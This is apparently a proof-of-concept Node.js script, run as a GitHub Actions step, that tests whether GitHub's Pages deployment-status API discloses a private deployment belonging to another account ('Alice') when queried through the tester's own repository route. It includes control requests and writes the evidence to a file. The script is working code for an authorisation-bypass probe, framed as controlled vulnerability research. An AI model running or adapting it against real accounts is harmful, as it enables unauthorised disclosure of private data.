'use strict'

const crypto = require('crypto')
const fs = require('fs')
const path = require('path')

const EXPECTED_REPOSITORY = 'mongodb-sage-bot/pages-route-fixture-bob-20260823'
const FABRICATED_ID = '0000000000000000000000000000000000000001'
const SHA = /^[0-9a-f]{40}$/
const sha256 = value => crypto.createHash('sha256').update(value).digest('hex')

async function getStatus(apiUrl, token, deploymentId) {
  const [owner, repo] = EXPECTED_REPOSITORY.split('/')
  const url = new URL(`/repos/${owner}/${repo}/pages/deployments/${deploymentId}`, apiUrl)
  const headers = {
    accept: 'application/vnd.github+json',
    'user-agent': 'controlled-cross-private-pages-status-probe/1.0',
    'x-github-api-version': '2022-11-28'
  }
  if (token) headers.authorization = `Bearer ${token}`
  const response = await fetch(url, {headers})
  const raw = Buffer.from(await response.arrayBuffer())
  let json = null
  try {
    json = JSON.parse(raw.toString('utf8'))
  } catch (_) {}
  return {
    status: response.status,
    responseBytes: raw.length,
    responseSha256: sha256(raw),
    topLevelKeys: json && typeof json === 'object' ? Object.keys(json).sort() : [],
    deploymentState: typeof json?.status === 'string' ? json.status : null
  }
}

function record(label, result) {
  console.log(`${label}_http=${result.status}`)
  console.log(`${label}_response_bytes=${result.responseBytes}`)
  console.log(`${label}_response_sha256=${result.responseSha256}`)
  console.log(`${label}_top_level_keys=${result.topLevelKeys.join(',') || 'none'}`)
  console.log(`${label}_deployment_state=${result.deploymentState || 'empty'}`)
}

async function main() {
  if (process.env.GITHUB_REPOSITORY !== EXPECTED_REPOSITORY) {
    throw new Error('unexpected caller repository')
  }
  const bobControlId = process.env.INPUT_BOB_CONTROL_DEPLOYMENT_ID
  const alicePrivateId = process.env.INPUT_ALICE_PRIVATE_DEPLOYMENT_ID
  if (!SHA.test(bobControlId || '') || !SHA.test(alicePrivateId || '')) {
    throw new Error('unexpected deployment ID format')
  }
  const githubToken = process.env.GITHUB_TOKEN
  const apiUrl = process.env.GITHUB_API_URL || 'https://api.github.com'
  if (!githubToken) throw new Error('GITHUB_TOKEN is unavailable')

  const self = await getStatus(apiUrl, githubToken, bobControlId)
  record('bob_self_control', self)
  if (self.status !== 200 || self.deploymentState !== 'succeed') {
    throw new Error('Bob self deployment control failed')
  }

  const fabricated = await getStatus(apiUrl, githubToken, FABRICATED_ID)
  record('fabricated_id_control', fabricated)
  if (fabricated.status !== 200 || fabricated.deploymentState !== '') {
    throw new Error('fabricated deployment ID control was not empty')
  }

  const unauthenticated = await getStatus(apiUrl, null, alicePrivateId)
  record('unauthenticated_foreign_control', unauthenticated)

  const foreign = await getStatus(apiUrl, githubToken, alicePrivateId)
  record('alice_private_deployment_under_bob_route', foreign)
  const foreignStateDisclosed = foreign.status === 200 && Boolean(foreign.deploymentState)
  console.log(`cross_private_deployment_state_disclosed=${foreignStateDisclosed}`)

  const evidence = {
    repository: EXPECTED_REPOSITORY,
    privateVictimRepository: 'GougasseHamza/pages-status-victim-alice-20260823',
    victimAccessControl: 'Bob account repository lookup returned 404',
    proofCeiling: 'deployment status only; no cancel or deployment mutation',
    self,
    fabricated,
    unauthenticated,
    foreign,
    foreignStateDisclosed
  }
  const outputPath = path.join(process.env.RUNNER_TEMP, 'cross-private-pages-status-evidence.json')
  fs.writeFileSync(outputPath, `${JSON.stringify(evidence)}\n`, {mode: 0o600})
  console.log(`safe_evidence_written=${fs.existsSync(outputPath)}`)
}

main().catch(error => {
  console.error(`controlled_cross_private_status_probe_error=${error.message}`)
  process.exitCode = 1
})
